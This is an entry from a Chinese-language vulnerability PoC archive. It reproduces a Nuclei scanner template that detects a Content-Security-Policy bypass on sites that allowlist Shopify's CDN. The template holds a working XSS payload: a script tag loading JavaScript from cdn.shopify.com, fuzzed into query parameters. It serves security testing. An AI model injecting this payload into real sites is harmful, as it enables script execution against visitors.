---
title: 'shopify-cdn-csp-bypass: Content-Security-Policy Bypass - Shopify CDN'
cve: ''
severity: 中危
type: ''
vendor: ''
product: shopify cdn csp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/shopify-cdn-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/OyS8_h-QYO1wI4MxiGNNyYHNN5AuDngOaGm7ND7OI4Nn4ZYWzmc6r35f2KXj2QKf6Kii7ba1ASXL4apACYFJH7eWfiktRmxsOpZGysdjGAZ8kGKZxg
references:
- https://www.shopside.com.au/post/solving-shopifys-content-security-policies-requirement
- https://shopside.medium.com/solving-shopifys-content-security-policies-requirement-cb2b433e4e45
- https://shopify.dev/docs/storefronts/headless/hydrogen/content-security-policy
- https://community.shopify.com/t/app-rejected-due-to-missing-csp-headers-but-which-urls-must-they-be-added-on/196052
- https://infosecwriteups.com/bypassing-csp-via-url-parser-confusions-xss-on-netlifys-image-cdn-755a27065fd9
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://community.shopify.com/t/creating-a-content-security-meta-tag-that-works-with-shopify/181585
- https://shopify.dev/docs/api/hydrogen/latest/utilities/createcontentsecuritypolicy
- https://community.shopify.com/t/is-there-a-way-to-remove-content-security-policy-frame-ancestors-none-from-servers-header/78223
---

# shopify-cdn-csp-bypass: Content-Security-Policy Bypass - Shopify CDN

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OyS8_h-QYO1wI4MxiGNNyYHNN5AuDngOaGm7ND7OI4Nn4ZYWzmc6r35f2KXj2QKf6Kii7ba1ASXL4apACYFJH7eWfiktRmxsOpZGysdjGAZ8kGKZxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：shopify cdn csp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: shopify-cdn-csp-bypass

info:
  name: Content-Security-Policy Bypass - Shopify CDN
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,shopify-cdn,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "shopify.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: shopify_cdn_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://cdn.shopify.com/s/files/1/0714/7936/1848/files/a.js"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "shopify_cdn_csp_xss == true"
# digest: 4b0a00483046022100d3cbcdbb1de365cc5631ddc3a412e8f566eb158a022356310bc74934e4cfacce022100d43d9174bba9fa6d978d6c9c589e5a7c3b9aa80a8ac4b44dcd048191f6b0d1b7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_shopify-cdn-csp-bypass-content-security-policy-bypass-shopify-cdn.yaml`](../../pocs/2025/2025_shopify-cdn-csp-bypass-content-security-policy-bypass-shopify-cdn.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/shopify-cdn-csp-bypass.yaml
- https://www.shopside.com.au/post/solving-shopifys-content-security-policies-requirement
- https://shopside.medium.com/solving-shopifys-content-security-policies-requirement-cb2b433e4e45
- https://shopify.dev/docs/storefronts/headless/hydrogen/content-security-policy
- https://community.shopify.com/t/app-rejected-due-to-missing-csp-headers-but-which-urls-must-they-be-added-on/196052
- https://infosecwriteups.com/bypassing-csp-via-url-parser-confusions-xss-on-netlifys-image-cdn-755a27065fd9
- https://www.cobalt.io/blog/csp-and-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://community.shopify.com/t/creating-a-content-security-meta-tag-that-works-with-shopify/181585
- https://shopify.dev/docs/api/hydrogen/latest/utilities/createcontentsecuritypolicy
- https://community.shopify.com/t/is-there-a-way-to-remove-content-security-policy-frame-ancestors-none-from-servers-header/78223
